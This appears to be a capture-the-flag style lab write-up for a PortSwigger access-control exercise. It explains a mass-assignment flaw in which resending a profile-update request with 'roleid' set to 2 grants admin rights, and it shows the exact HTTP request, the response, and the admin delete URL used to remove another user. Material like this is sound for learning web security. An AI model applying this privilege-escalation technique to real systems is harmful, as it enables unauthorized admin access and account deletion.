# [Access Control] User role can be modified in user profile

> Difficulty: Apprentice
> Tags: BSCP, PortSwigger, Access Control, Apprentice

## Overview
A profile-update endpoint trusts a privilege field (`roleid`) supplied in the request body (mass assignment / overposting). The rendered form only exposes an email field, but the API accepts more — allowing a low-privileged user to promote themselves to admin and delete another account.

## Vulnerability
`POST /my-account/change-email` returns the account object as JSON, including `roleid`. Fields the server is willing to **read back** are also **writable**: resubmitting the request with `"roleid":2` persists the elevated role. Admin access to `/admin` is gated solely on `roleid === 2`, so this single write grants full admin capability.

## Exploitation
1. Trigger an email change as `wiener` and inspect the response — it leaks the `roleid` field, signalling the object is mass-assignable.
   ![screenshot: change-email response exposing roleid](img/user-role-can-be-modified-in-user-profile-01.png)

2. Resend the request with `roleid` set to the admin value. The response reflects `roleid: 2`.
   ```
   POST /my-account/change-email HTTP/2
   Content-Type: text/plain;charset=UTF-8

   {"email":"wiener@normal-user.net","roleid":2}
   ```
   ```
   HTTP/2 302 Found
   { "username":"wiener", "email":"wiener@normal-user.net", "roleid":2 }
   ```
   ![screenshot: modified request and response with roleid 2](img/user-role-can-be-modified-in-user-profile-02.png)

3. `/admin` now serves the admin panel that was previously forbidden.
   ![screenshot: admin panel now accessible](img/user-role-can-be-modified-in-user-profile-03.png)

4. Delete the target user via the panel's delete action (`GET /admin/delete?username=carlos`).
   ![screenshot: carlos deleted, lab solved](img/user-role-can-be-modified-in-user-profile-04.png)

## Key takeaway
Any field a server reflects in a response may also be assignable — when a profile response exposes a role/privilege field, resubmit it (overposting) to test for privilege escalation.
